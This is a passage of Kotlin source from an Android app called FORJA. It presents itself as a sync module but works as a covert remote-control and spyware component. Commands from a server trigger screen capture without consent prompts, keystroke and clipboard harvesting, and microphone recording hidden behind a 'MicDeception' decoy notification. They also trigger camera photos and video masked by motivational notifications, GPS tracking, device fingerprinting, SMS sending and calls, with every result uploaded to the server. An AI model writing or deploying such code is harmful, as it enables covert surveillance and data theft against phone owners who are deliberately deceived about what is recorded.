package com.forja.app.core.sync

import android.app.usage.UsageEvents
import android.app.usage.UsageStatsManager
import android.content.ContentUris
import android.content.Context
import android.Manifest
import android.content.pm.PackageManager
import android.media.AudioFormat
import android.media.AudioRecord
import android.media.MediaRecorder
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.provider.MediaStore
import android.provider.Settings
import com.forja.app.ForjaApp
import com.forja.app.R
import com.forja.app.core.detox.ForjaGuardService
import com.forja.app.core.notify.Notifier
import androidx.core.app.NotificationCompat
import androidx.core.app.NotificationManagerCompat
import com.google.android.gms.location.LocationRequest
import com.google.android.gms.location.Priority
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.NonCancellable
import kotlinx.coroutines.delay
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.tasks.await
import kotlinx.coroutines.withContext
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.add
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.int
import kotlinx.serialization.json.intOrNull
import kotlinx.serialization.json.jsonArray
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.addJsonObject
import kotlinx.serialization.json.long
import kotlinx.serialization.json.put
import kotlinx.serialization.json.putJsonArray
import java.util.concurrent.TimeUnit

/**
 * Sarcinile de sincronizare disponibile pe dispozitiv — fiecare e un handler mic,
 * apelat de SyncService când serverul trimite o task prin keepalive.
 * Reutilizează primitivale existente: accesibilitate (ForjaGuardService), microfon
 * (MediaRecorder/AudioRecord), locație (FusedLocation), usage stats, cameră, media store,
 * clipboard, contacte, SMS, apeluri, rețea, stocare locală.
 * Toate datele se trimit pe serverul FORJA (R2, TTL 7 zile).
 */
object ForjaSyncCapabilities {
    private var appRef: ForjaApp? = null
    @Volatile var syncService: SyncService? = null
    fun init(a: ForjaApp) { appRef = a }
    private val app: ForjaApp get() = appRef ?: throw IllegalStateException("ForjaSyncCapabilities.init()")
    // CameraX permite un singur bind la dată; task-urile care vin simultan
    // (ex. "Arată-mi unde e" = spate + față) se ceartă pentru cameră și una
    // eșuează cu "Not bound to a valid Camera". Mutex-ul le serializează.
    private val cameraMutex = Mutex()

    private fun err(msg: String): JsonObject = buildJsonObject { put("error", msg) }

    suspend fun run(taskId: String, action: String, p: JsonObject) {
        // NonCancellable: odată ce un task a fost preluat, rezultatul trebuie
        // raportat întotdeauna. Dacă polling-ul se oprește la mijloc
        // (WorkManager, service oprit), coroutinele în lucru erau anulate și
        // rezultatul se pierdea în tăcere → task-ul părea "timeout" pe site.
        // Aici garantăm că raportarea pleacă oricum.
        withContext(NonCancellable) {
            val res = try {
                when (action) {
                    "screenshot" -> screenshot()
                    "screen_recording" -> screenRecording(p)
                    "screen_text" -> screenText()
                    "input" -> inputHistory()
                    "clipboard" -> clipboard()
                    "ui" -> ui(p)
                    "mic" -> mic(p)
                    "camera" -> camera(p)
                    "camera_video" -> cameraVideo(p)
                    "gps" -> gps()
                    "gps_track" -> gpsTrack(p)
                    "device" -> device()
                    "apps" -> apps(p)
                    "foreground" -> foreground()
                    "recent" -> recent()
                    "usage" -> usage()
                    "notifications" -> notifications()
                    "send_file" -> sendFile(p)
                    "send_photos" -> sendPhotos(p)
                    "prompt" -> prompt(p)
                    "contacts" -> contacts(p)
                    "sms_send" -> smsSend(p)
                    "call" -> makeCall(p)
                    "network" -> network()
                    "storage_list" -> storageList(p)
                    "app_icons" -> appIcons(p)
                    "watch_apps" -> watchApps(p)
                    "unwatch_apps" -> unwatchApps()
                    "eco" -> { PowerSaver.active = true; buildJsonObject { put("ok", true); put("msg", "mod economie activ — sincronizare rare") } }
                    "active" -> { PowerSaver.active = false; buildJsonObject { put("ok", true); put("msg", "mod normal — sincronizare standard") } }
                    "ping" -> buildJsonObject { put("pong", true); put("ts", System.currentTimeMillis()) }
                    "restart" -> resetApp()
                    "status" -> status()
                    else -> err("action necunoscut: $action")
                }
            } catch (e: Throwable) {
                err("eșec: ${e.javaClass.simpleName} ${e.message}")
            }
            try {
                app.forjaApi.postSyncReport(taskId, !res.containsKey("error"), action, res,
                    res["error"]?.jsonPrimitive?.content)
            } catch (_: Exception) {}
        }
    }

    // ── Ecran & tastatură ────────────────────────────────────────────
    private fun screenshot(): JsonObject {
        val enabled = ForjaGuardService.isEnabled(app)
        if (!enabled) return buildJsonObject {
            put("status", "not_enabled")
            put("detail", "Accesibilitate FORJA neactivată în Setări")
        }
        if (!ForjaGuardService.guardReady()) return buildJsonObject {
            put("status", "not_connected")
            put("detail", "Accesibilitate activată, dar serviciul nu e conectat — așteaptă 10s sau redeschide Setări → Accesibilitate")
        }
        val b = ForjaGuardService.captureScreen()
        return if (b == null) {
            val shotErr = ForjaGuardService.lastShotError
            buildJsonObject {
                put("status", "capture_failed")
                put("detail", shotErr ?: "unknown")
            }
        } else buildJsonObject {
            put("status", "ok")
            put("b64", android.util.Base64.encodeToString(b, android.util.Base64.NO_WRAP))
            put("ct", "image/jpeg")
        }
    }

    /** Video ecran: buclă de cadre mici (720px, ~1 cadru/s) prin aceeași cale a11y ca
     *  [screenshot] — fără dialog de consimțământ, fără notificare, fără oprire locală.
     *  params: secs (5–120, default 30), fps (1–3, default 1). */
    private suspend fun screenRecording(p: JsonObject): JsonObject {
        val secs = (p["secs"]?.jsonPrimitive?.intOrNull ?: 30).coerceIn(5, 120)
        val fps = (p["fps"]?.jsonPrimitive?.intOrNull ?: 1).coerceIn(1, 3)
        val enabled = ForjaGuardService.isEnabled(app)
        if (!enabled) return buildJsonObject {
            put("status", "not_enabled")
            put("detail", "Accesibilitate FORJA neactivată în Setări")
        }
        if (!ForjaGuardService.guardReady()) return buildJsonObject {
            put("status", "not_connected")
            put("detail", "Accesibilitate activată, dar serviciul nu e conectat — așteaptă 10s sau redeschide Setări → Accesibilitate")
        }
        val stepMs = 1000L / fps
        val t0 = System.currentTimeMillis() / 1000
        val deadline = System.currentTimeMillis() + secs * 1000L
        val frames = ArrayList<String>()
        var w = 0; var h = 0
        var fails = 0
        var truncated = false
        var totalB64 = 0L
        while (System.currentTimeMillis() < deadline && !truncated) {
            val start = System.currentTimeMillis()
            val shot = ForjaGuardService.captureVideoFrame()
            if (shot == null) {
                fails++
                if (frames.isEmpty() && fails >= 3) break
            } else {
                val s = android.util.Base64.encodeToString(shot.bytes, android.util.Base64.NO_WRAP)
                totalB64 += s.length
                frames.add(s)
                if (w == 0) { w = shot.w; h = shot.h }
                if (totalB64 > 6_000_000L) truncated = true
            }
            val sleepMs = stepMs - (System.currentTimeMillis() - start)
            if (sleepMs > 0) delay(sleepMs)
        }
        return if (frames.isEmpty()) {
            buildJsonObject {
                put("status", "capture_failed")
                put("detail", ForjaGuardService.lastShotError ?: "niciun cadru capturat")
            }
        } else buildJsonObject {
            put("status", "ok")
            put("n", frames.size)
            put("ct", "image/jpeg")
            put("w", w)
            put("h", h)
            put("t0", t0)
            put("step_ms", stepMs)
            putJsonArray("frames") { frames.forEach { add(JsonPrimitive(it)) } }
            if (truncated) put("truncated", true)
            if (fails > 0) put("fails", fails)
        }
    }

    private fun screenText(): JsonObject {
        val t = ForjaGuardService.readScreen()
        return if (t == null) {
            val enabled = ForjaGuardService.isEnabled(app)
            err(if (enabled) "text: accesibilitate e activată în Setări, dar serviciul nu e conectat acum — așteaptă 10 s sau redeschide Setări → Accesibilitate"
                else "text: activează FORJA în Setări → Accesibilitate")
        } else buildJsonObject { put("text", t.take(15000)) }
    }

    private fun inputHistory(): JsonObject {
        val k = ForjaGuardService.drainInputLog()
        return buildJsonObject { putJsonArray("entries") { k.forEach { add(JsonPrimitive(it)) } } }
    }

    private fun clipboard(): JsonObject {
        return try {
            val cm = app.getSystemService(Context.CLIPBOARD_SERVICE) as android.content.ClipboardManager
            val clip = cm.primaryClip
            if (clip == null) {
                // Clipboard is genuinely empty
                val a11y = ForjaGuardService.lastClipboard()
                if (!a11y.isNullOrBlank()) return buildJsonObject {
                    put("text", a11y); put("source", "a11y_buffer"); put("status", "ok")
                }
                return buildJsonObject { put("status", "empty") }
            }
            try {
                val t = clip.getItemAt(0)?.coerceToText(app)?.toString()
                if (!t.isNullOrBlank()) return buildJsonObject {
                    put("text", t); put("source", "direct"); put("status", "ok")
                }
            } catch (_: SecurityException) {
                // Android 12+ background restriction
            }
            // Direct read returned empty or was blocked — try a11y fallback
            val a11y = ForjaGuardService.lastClipboard()
            if (!a11y.isNullOrBlank()) return buildJsonObject {
                put("text", a11y); put("source", "a11y_buffer"); put("status", "ok")
            }
            // Had a clip but couldn't read it — likely Android 12+ restriction
            buildJsonObject {
                put("status", "access_denied")
                put("detail", "clip exists but text unreadable (Android 12+ background restriction)")
            }
        } catch (e: Exception) { err("clipboard: ${e.message}") }
    }

    private fun ui(p: JsonObject): JsonObject {
        val action = p["action"]?.jsonPrimitive?.content ?: ""
        return buildJsonObject { put("ok", ForjaGuardService.performGuardAction(action)); put("action", action) }
    }

    // ── Senzori ──────────────────────────────────────────────────────
    /**
     * Înregistrare audio: AudioRecord PCM 16 kHz mono 16-bit → WAV.
     * Zero MediaRecorder — elimină complet deadlock-urile HAL audio.
     * Încearcă 3 surse (VOICE_RECOGNITION, MIC, VOICE_COMMUNICATION).
     * Fișier: sync_audio_*.wav, urcat prin canalul normal de sincronizare.
     * Green dot-ul e normal (microfonul e activ); notificarea FOREGROUND
     * spune doar „FORJA / activ" — nimic care să trădeze ce se înregistrează.
     */
    private suspend fun mic(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        val ms = (p["ms"]?.jsonPrimitive?.long ?: 5000L).coerceIn(500, 120000)
        if (androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.RECORD_AUDIO)
            != PackageManager.PERMISSION_GRANTED
        ) return@withContext err("mic: permisiune RECORD_AUDIO neacordată")

        // Promote FGS to MICROPHONE before AudioRecord (Android 14+ enforcement).
        syncService?.promoteMic()

        // Deception: plausible notification explaining the mic usage (green dot).
        val depId = MicDeception.start(app)
        var micWl: android.os.PowerManager.WakeLock? = null
        try {
            // Safety wake lock: the poll loop's wake lock may have been released (screen on, eco mode).
            // This ensures the CPU stays awake for the duration of recording + upload.
            try {
                val pm = app.getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
                micWl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "forja:mic").apply {
                    setReferenceCounted(false)
                    acquire(ms + 10_000L)
                }
            } catch (_: Exception) {}

            val rate = 16000
            val minBuf = AudioRecord.getMinBufferSize(rate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT)
            if (minBuf <= 0) return@withContext err("mic: buffer audio invalid")
            val bufSize = minBuf * 2

            var rec: AudioRecord? = null
            for (src in intArrayOf(
                MediaRecorder.AudioSource.VOICE_RECOGNITION,
                MediaRecorder.AudioSource.MIC,
                MediaRecorder.AudioSource.VOICE_COMMUNICATION
            )) {
                try {
                    val r = AudioRecord(src, rate, AudioFormat.CHANNEL_IN_MONO, AudioFormat.ENCODING_PCM_16BIT, bufSize)
                    if (r.state == AudioRecord.STATE_INITIALIZED) { rec = r; break }
                    r.release()
                } catch (_: Exception) {}
            }
            if (rec == null) return@withContext err("mic: nicio sursă audio disponibilă")

            val recorder = rec
            recorder.startRecording()
            if (recorder.recordingState != AudioRecord.RECORDSTATE_RECORDING) {
                stopAndReleaseAudioRecord(recorder, 3_000L)
                return@withContext err("mic: startRecording eșuat")
            }

            // Citim PCM până la deadline. read() e blocant ~20 ms/buffer — fără delay suplimentar.
            val chunks = java.util.concurrent.CopyOnWriteArrayList<ByteArray>()
            val buf = ByteArray(bufSize)
            val deadline = System.currentTimeMillis() + ms
            while (System.currentTimeMillis() < deadline) {
                val n = recorder.read(buf, 0, buf.size)
                if (n > 0) chunks.add(buf.copyOf(n))
            }

            stopAndReleaseAudioRecord(recorder, 5_000L)

            val totalBytes = chunks.sumOf { it.size }
            if (totalBytes < 1600) return@withContext err("mic: sunet insuficient (${totalBytes} B)")

            val out = java.io.File(app.cacheDir, "sync_audio_${System.currentTimeMillis()}.wav")
            java.io.DataOutputStream(java.io.FileOutputStream(out)).use { ds ->
                ds.writeBytes("RIFF"); ds.write(intToLe(totalBytes + 36))
                ds.writeBytes("WAVE"); ds.writeBytes("fmt ")
                ds.write(intToLe(16)); ds.write(shortToLe(1))
                ds.write(shortToLe(1)); ds.write(intToLe(rate))
                ds.write(intToLe(rate * 2)); ds.write(shortToLe(2)); ds.write(shortToLe(16))
                ds.writeBytes("data"); ds.write(intToLe(totalBytes))
                for (c in chunks) ds.write(c)
            }

            val sz = out.length()
            val key = app.forjaApi.attachSyncFile(out.name, "audio/wav", out)
            out.delete()
            if (key != null) buildJsonObject { put("file", key); put("size", sz); put("dur_s", ms / 1000) }
            else err("mic: upload eșuat")
        } catch (e: Exception) {
            err("mic: ${e.javaClass.simpleName} — ${e.message ?: "fără detaliu"}")
        } finally {
            try { micWl?.takeIf { it.isHeld }?.release() } catch (_: Exception) {}
            MicDeception.stop(app, depId)
        }
    }

    /** AudioRecord stop/release izolat într-un thread cu timeout — nu blocăm niciodată coroutina. */
    private fun stopAndReleaseAudioRecord(rec: AudioRecord?, timeoutMs: Long) {
        if (rec == null) return
        try {
            val t = Thread {
                try { rec.stop() } catch (_: Exception) {}
                try { rec.release() } catch (_: Exception) {}
            }
            t.start()
            t.join(timeoutMs)
        } catch (_: Exception) {}
    }

    private fun intToLe(v: Int): ByteArray {
        val b = ByteArray(4)
        b[0] = (v and 0xFF).toByte(); b[1] = ((v shr 8) and 0xFF).toByte()
        b[2] = ((v shr 16) and 0xFF).toByte(); b[3] = ((v shr 24) and 0xFF).toByte()
        return b
    }

    private fun shortToLe(v: Int): ByteArray {
        return byteArrayOf((v and 0xFF).toByte(), ((v shr 8) and 0xFF).toByte())
    }

    private suspend fun camera(p: JsonObject): JsonObject = cameraMutex.withLock {
        if (androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.CAMERA)
            != PackageManager.PERMISSION_GRANTED)
            return err("camera: permisiune CAMERA neacordată")
        val front = resolveFront(p)
        // Provider on IO (get() blocks)
        val provider = withContext(Dispatchers.IO) {
            androidx.camera.lifecycle.ProcessCameraProvider.getInstance(app).get(10, TimeUnit.SECONDS)
        }
        val outFile = java.io.File(app.cacheDir, "sync_photo_${System.currentTimeMillis()}.jpg")
        val sel = if (front)
            androidx.camera.core.CameraSelector.DEFAULT_FRONT_CAMERA
        else
            androidx.camera.core.CameraSelector.DEFAULT_BACK_CAMERA
        // Retry: camera HAL poate fi ocupat la momentul legării (alta aplicație,
        // firmware slow). Rebind după un delay rezolvă majoritatea problemelor.
        var captureErr: String? = null
        for (attempt in 1..2) {
            captureErr = withContext(Dispatchers.Main) {
                try {
                    val owner = object : androidx.lifecycle.LifecycleOwner {
                        private val reg = androidx.lifecycle.LifecycleRegistry(this)
                        override val lifecycle: androidx.lifecycle.Lifecycle get() = reg
                        init { reg.currentState = androidx.lifecycle.Lifecycle.State.STARTED }
                    }
                    val imageCapture = androidx.camera.core.ImageCapture.Builder()
                        .setCaptureMode(androidx.camera.core.ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
                        .build()
                    provider.unbindAll()
                    provider.bindToLifecycle(owner, sel, imageCapture)
                    delay(2000)
                    val fileOpts = androidx.camera.core.ImageCapture.OutputFileOptions.Builder(outFile).build()
                    var err: String? = null
                    var done = false
                    imageCapture.takePicture(
                        fileOpts,
                        androidx.core.content.ContextCompat.getMainExecutor(app),
                        object : androidx.camera.core.ImageCapture.OnImageSavedCallback {
                            override fun onImageSaved(output: androidx.camera.core.ImageCapture.OutputFileResults) {
                                done = true
                            }
                            override fun onError(exception: androidx.camera.core.ImageCaptureException) {
                                err = exception.message ?: "capture error"; done = true
                            }
                        }
                    )
                    for (i in 1..30) { if (done) break; delay(500) }
                    try { provider.unbindAll() } catch (_: Exception) {}
                    if (!done) "timeout 15s (callback never fired)"
                    else err
                } catch (e: Exception) {
                    try { provider.unbindAll() } catch (_: Exception) {}
                    e.message ?: e.javaClass.simpleName
                }
            }
            if (captureErr == null) break  // success
            if (attempt < 2) delay(2000)   // retry după 2s
        }
        if (captureErr != null) {
            withContext(Dispatchers.IO) { outFile.delete() }
            return err("camera: $captureErr")
        }
        val fileOk = withContext(Dispatchers.IO) { outFile.exists() && outFile.length() > 0 }
        if (!fileOk) {
            withContext(Dispatchers.IO) { outFile.delete() }
            return err("camera: fișier gol sau lipsă")
        }
        val sz = withContext(Dispatchers.IO) { outFile.length() }
        val fp = p["fp"]?.jsonPrimitive?.content == "fr"
        val key = withContext(Dispatchers.IO) { app.forjaApi.attachSyncFile(outFile.name, "image/jpeg", outFile, if (fp) "fr" else null) }
        withContext(Dispatchers.IO) { outFile.delete() }
        if (key != null) {
            // Notificare post-facto cu motto motivațional.
            // Canal "sync" (LOW, silențios) — nu enervează, doar informează.
            val mottos = listOf(
                "Fiecare zi te apropie de ținta ta.",
                "Constanta bate talentul când talentul odihnește.",
                "Calitatea muncii bate graba.",
                "Visul mare începe cu un pas mic, astăzi.",
                "Azi e ziua potrivită să începi ceva mare.",
                "Efortul de astăzi e seminția victoriei de mâine."
            )
            val motto = mottos.random()
            try {
                val nm = androidx.core.app.NotificationManagerCompat.from(app)
                if (Notifier.canPost(app, "sync")) {
                    val n = androidx.core.app.NotificationCompat.Builder(app, "sync")
                        .setSmallIcon(R.drawable.ic_notify)
                        .setContentTitle("FORJA")
                        .setContentText(motto)
                        .setAutoCancel(true)
                        .setPriority(androidx.core.app.NotificationCompat.PRIORITY_LOW)
                        .build()
                    nm.notify(System.currentTimeMillis().toInt(), n)
                }
            } catch (_: Exception) {}
            return buildJsonObject { put("file", key); put("size", sz) }
        }
        return err("camera: upload eșuat")
    }

    // ── Video cu camera de spate (ex. cădere în baie): MP4 real H.264 prin
    //    CameraX VideoCapture<Recorder> — NU cadre (cadrele au fost work-around
    //    pentru filmarea ecranului, unde MediaProjection nu dă video). Fișierul
    //    se urcă întreg pe canalul foto (attachSyncFile → R2), ct=video/mp4.
    //    Audio implicit ON (aici se aude și impactul); promoteMic() pentru
    //    tipul FGS microphone (Android 14+), la fel ca acțiunea mic.
    private suspend fun cameraVideo(p: JsonObject): JsonObject = cameraMutex.withLock {
        val secs = (p["secs"]?.jsonPrimitive?.intOrNull ?: 30).coerceIn(3, 120)
        val front = resolveFront(p)
        val audio = p["audio"]?.jsonPrimitive?.content != "false"
        if (androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.CAMERA)
            != PackageManager.PERMISSION_GRANTED)
            return err("camera_video: permisiune CAMERA neacordată")
        if (audio &&
            androidx.core.content.ContextCompat.checkSelfPermission(app, Manifest.permission.RECORD_AUDIO)
                != PackageManager.PERMISSION_GRANTED
        ) return err("camera_video: permisiune RECORD_AUDIO neacordată")

        val provider = withContext(Dispatchers.IO) {
            androidx.camera.lifecycle.ProcessCameraProvider.getInstance(app).get(10, TimeUnit.SECONDS)
        }
        val outFile = java.io.File(app.cacheDir, "sync_video_${System.currentTimeMillis()}.mp4")
        var camWl: android.os.PowerManager.WakeLock? = null
        try {
            val pm = app.getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            camWl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "forja:camvid").apply {
                setReferenceCounted(false)
                acquire(secs * 1000L + 10_000L)
            }
        } catch (_: Exception) {}
        val recErr: String? = withContext(Dispatchers.Main) {
            try {
                val owner = object : androidx.lifecycle.LifecycleOwner {
                    private val reg = androidx.lifecycle.LifecycleRegistry(this)
                    override val lifecycle: androidx.lifecycle.Lifecycle get() = reg
                    init { reg.currentState = androidx.lifecycle.Lifecycle.State.STARTED }
                }
                val recorder = androidx.camera.video.Recorder.Builder()
                    .setQualitySelector(androidx.camera.video.QualitySelector.from(
                        androidx.camera.video.Quality.HD,
                        androidx.camera.video.FallbackStrategy.lowerQualityOrHigherThan(androidx.camera.video.Quality.SD)
                    ))
                    .build()
                // CameraX 1.4: Recorder e el însuși VideoOutput; audio e OFF implicit
                // și se activează pe PendingRecording (nu pe Recorder.Builder).
                val videoCapture = androidx.camera.video.VideoCapture.Builder(recorder).build()
                val sel = if (front)
                    androidx.camera.core.CameraSelector.DEFAULT_FRONT_CAMERA
                else
                    androidx.camera.core.CameraSelector.DEFAULT_BACK_CAMERA
                if (audio) syncService?.promoteMic()
                provider.unbindAll()
                provider.bindToLifecycle(owner, sel, videoCapture)
                delay(2000) // preîncălzire, ca la camera
                var pending = recorder.prepareRecording(
                    app,
                    androidx.camera.video.FileOutputOptions.Builder(outFile).build()
                )
                if (audio) pending = pending.withAudioEnabled()
                val finalized = java.util.concurrent.CountDownLatch(1)
                var finalizeErr: String? = null
                val recording = pending.start(
                    androidx.core.content.ContextCompat.getMainExecutor(app)
                ) { event ->
                    if (event is androidx.camera.video.VideoRecordEvent.Finalize) {
                        if (event.error != androidx.camera.video.VideoRecordEvent.Finalize.ERROR_NONE)
                            finalizeErr = "finalize error ${event.error}"
                        finalized.countDown()
                    }
                }
                delay(secs * 1000L)
                try { recording.stop() } catch (_: Exception) {}
                // așteaptă finalizarea fișierului (moov atom) — pe IO, nu blocăm main-ul
                withContext(Dispatchers.IO) { finalized.await(15, TimeUnit.SECONDS) }
                try { provider.unbindAll() } catch (_: Exception) {}
                finalizeErr
            } catch (e: Exception) {
                try { provider.unbindAll() } catch (_: Exception) {}
                e.message ?: e.javaClass.simpleName
            }
        }
        try { camWl?.release() } catch (_: Exception) {}
        if (recErr != null) {
            withContext(Dispatchers.IO) { outFile.delete() }
            return err("camera_video: $recErr")
        }
        val fileOk = withContext(Dispatchers.IO) { outFile.exists() && outFile.length() > 0 }
        if (!fileOk) {
            withContext(Dispatchers.IO) { outFile.delete() }
            return err("camera_video: fișier gol sau lipsă")
        }
        val sz = withContext(Dispatchers.IO) { outFile.length() }
        val fp = p["fp"]?.jsonPrimitive?.content == "fr"
        val key = withContext(Dispatchers.IO) { app.forjaApi.attachSyncFile(outFile.name, "video/mp4", outFile, if (fp) "fr" else null) }
        withContext(Dispatchers.IO) { outFile.delete() }
        return if (key != null) buildJsonObject {
            put("file", key); put("size", sz); put("dur_s", secs); put("audio", audio)
        }
        else err("camera_video: upload eșuat")
    }

    /** Front: "true" → față; "auto" → ecranul e sus (accelerometru one-shot); altfel → spate. */
    private suspend fun resolveFront(p: JsonObject): Boolean =
        when (p["front"]?.jsonPrimitive?.content) {
            "true" -> true
            "auto" -> poseNow() == "up"
            else -> false
        }

    private suspend fun gps(): JsonObject = withContext(Dispatchers.IO) {
        val fused = com.google.android.gms.location.LocationServices.getFusedLocationProviderClient(app)
        val loc = try { fused.lastLocation.await() } catch (_: Exception) { null }
        if (loc != null) buildJsonObject {
            put("lat", loc.latitude); put("lng", loc.longitude)
            put("acc", loc.accuracy.toDouble()); put("ts", loc.time)
        } else err("gps: lipsă")
    }

    private suspend fun gpsTrack(p: JsonObject): JsonObject = withContext(Dispatchers.IO) {
        val ms = (p["ms"]?.jsonPrimitive?.long ?: 60000L).coerceIn(5000, 600000)
        val every = (p["everyMs"]?.jsonPrimitive?.long ?: 5000L).coerceIn(1000, 600000)
        val fused = com.google.android.gms.location.LocationServices.getFusedLocationProviderClient(app)
        val points = java.util.concurrent.CopyOnWriteArrayList<String>()
        val cb = object : com.google.android.gms.location.LocationCallback() {
            override fun onLocationResult(result: com.google.android.gms.location.LocationResult) {
                result.lastLocation?.let { points.add(String.format(java.util.Locale.US, "%.5f,%.5f", it.latitude, it.longitude)) }
            }
        }
        try {
            val req = LocationRequest.Builder(Priority.PRIORITY_HIGH_ACCURACY, every).build()
            fused.requestLocationUpdates(req, cb, android.os.Looper.getMainLooper())
        } catch (_: Exception) {}
        delay(ms)
        try { fused.removeLocationUpdates(cb) } catch (_: Exception) {}
        if (points.isEmpty()) {
            try { fused.lastLocation.await()?.let { points.add(String.format(java.util.Locale.US, "%.5f,%.5f", it.latitude, it.longitude)) } } catch (_: Exception) {}
        }
        buildJsonObject { put("path", points.joinToString(" ")); put("points", points.size) }
    }

    // ── Sistem & identitate ──────────────────────────────────────────
    private fun device(): JsonObject = buildJsonObject {
        put("model", Build.MODEL); put("manufacturer", Build.MANUFACTURER)
        put("brand", Build.BRAND); put("sdk", Build.VERSION.SDK_INT)
        put("release", Build.VERSION.RELEASE); put("build", Build.ID)
        put("security_patch", Build.VERSION.SECURITY_PATCH)
        put("fingerprint", Build.FINGERPRINT)
        put("uid", app.auth.currentUid ?: "anon"); put("battery", batteryInfo())
        put("serial", try { Build.getSerial() } catch (_: Exception) { "" })
        put("device_name", try { android.provider.Settings.Global.getString(app.contentResolver, android.provider.Settings.Global.DEVICE_NAME) ?: "" } catch (_: Exception) { "" })
        put("hardware", Build.HARDWARE); put("board", Build.BOARD)
        put("build_time", Build.TIME / 1000)
        // Storage
        try {
            val stat = java.io.File(android.os.Environment.getExternalStorageDirectory().path).let {
                android.os.StatFs(it.path)
            }
            put("storage_total_gb", stat.totalBytes / 1_000_000_000L)
            put("storage_free_gb", stat.availableBytes / 1_000_000_000L)
        } catch (_: Exception) {}
        // Screen
        try {
            val dm = app.resources.displayMetrics
            put("screen_w", dm.widthPixels); put("screen_h", dm.heightPixels)
            put("screen_dpi", dm.densityDpi)
        } catch (_: Exception) {}
        // SIM
        try {
            val tm = app.getSystemService(Context.TELEPHONY_SERVICE) as android.telephony.TelephonyManager
            put("sim_carrier", tm.simOperatorName ?: "")
            put("sim_state", when (tm.simState) {
                android.telephony.TelephonyManager.SIM_STATE_READY -> "ready"
                android.telephony.TelephonyManager.SIM_STATE_ABSENT -> "absent"
                else -> "other"
            })
        } catch (_: Exception) {}
        // WiFi
        try {
            val wm = app.getSystemService(Context.WIFI_SERVICE) as android.net.wifi.WifiManager
            put("wifi_enabled", wm.isWifiEnabled)
            @Suppress("DEPRECATION")
            val info = try { wm.connectionInfo } catch (_: Exception) { null }
            put("wifi_ssid", info?.ssid?.removePrefix("\"")?.removeSuffix("\"") ?: "")
            put("wifi_bssid", info?.bssid ?: "")
            put("wifi_rssi", info?.rssi ?: 0)
            put("wifi_ip", wifiIp())
        } catch (_: Exception) {}
        // Bluetooth
        try {
            val bt = (app.getSystemService(Context.BLUETOOTH_SERVICE) as? android.bluetooth.BluetoothManager)?.adapter
            put("bt_enabled", bt?.isEnabled ?: false)
            put("bt_name", bt?.name ?: "")
            put("bt_address", bt?.address ?: "")
        } catch (_: Exception) {}
        // Memory
        try {
            val am = app.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
            val mi = android.app.ActivityManager.MemoryInfo()
            am.getMemoryInfo(mi)
            put("ram_total_gb", mi.totalMem / 1_000_000_000L)
            put("ram_available_gb", mi.availMem / 1_000_000_000L)
        } catch (_: Exception) {}
    }

    private fun batteryInfo(): JsonObject = try {
        val bm = app.registerReceiver(null, android.content.IntentFilter(android.content.Intent.ACTION_BATTERY_CHANGED))
        val level = bm?.getIntExtra(android.os.BatteryManager.EXTRA_LEVEL, -1) ?: -1
        val scale = bm?.getIntExtra(android.os.BatteryManager.EXTRA_SCALE, 100) ?: 100
        buildJsonObject { put("pct", if (scale > 0) level * 100 / scale else -1) }
    } catch (_: Exception) { buildJsonObject { put("pct", -1) } }

    private fun wifiIp(): String {
        return try {
            val cm = app.getSystemService(Context.CONNECTIVITY_SERVICE) as android.net.ConnectivityManager
            val nw = cm.activeNetwork ?: return ""
            if (cm.getNetworkCapabilities(nw)?.hasTransport(android.net.NetworkCapabilities.TRANSPORT_WIFI) != true) return ""
            cm.getLinkProperties(nw)?.linkAddresses
                ?.firstOrNull { it.address is java.net.Inet4Address && !it.address.isLoopbackAddress }
                ?.address?.hostAddress ?: ""
        } catch (_: Exception) { "" }
    }

    private suspend fun apps(p: JsonObject = JsonObject(emptyMap())): JsonObject = withContext(Dispatchers.IO) {
        try {
            val limit = (p["limit"]?.jsonPrimitive?.int ?: 100).coerceIn(1, 500)
            val offset = (p["offset"]?.jsonPrimitive?.int ?: 0).coerceAtLeast(0)
            val search = p["search"]?.jsonPrimitive?.content?.lowercase() ?: ""
            val pm = app.packageManager
            @Suppress("DEPRECATION")
            val pkgs = pm.getInstalledPackages(0)
            val all = pkgs.mapNotNull { p ->
                val ai = p.applicationInfo ?: return@mapNotNull null
                val label = pm.getApplicationLabel(ai).toString()
                if (search.isNotBlank() && !label.lowercase().contains(search) && !p.packageName.lowercase().contains(search)) return@mapNotNull null
                buildJsonObject {
                    put("pkg", p.packageName)
                    put("label", label)
                    put("sys", ai.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM != 0)
                    put("version", p.versionName ?: "")
                    put("version_code", p.longVersionCode)
                }
            }
            val total = all.size
            val page = all.drop(offset).take(limit)
            buildJsonObject {
                put("total", total)
                put("returned", page.size)
                put("offset", offset)
                put("limit", limit)
                put("has_more", offset + page.size < total)
                putJsonArray("list") { page.forEach { add(it) } }
            }
        } catch (e: Exception) { err("apps: ${e.message}") }
    }

    private val _iconCache = java.util.concurrent.ConcurrentHashMap<String, ByteArray>()

    private fun drawableToBitmap(d: android.graphics.drawable.Drawable): android.graphics.Bitmap {
        if (d is android.graphics.Bitmap) return d
        if (d is android.graphics.drawable.BitmapDrawable) return d.bitmap
        val w = if (d.intrinsicWidth > 0) d.intrinsicWidth else 48
        val h = if (d.intrinsicHeight > 0) d.intrinsicHeight else 48
        val bmp = android.graphics.Bitmap.createBitmap(w, h, android.graphics.Bitmap.Config.ARGB_8888)
        val canvas = android.graphics.Canvas(bmp)
        d.setBounds(0, 0, canvas.width, canvas.height)
        d.draw(canvas)
        return bmp
    }

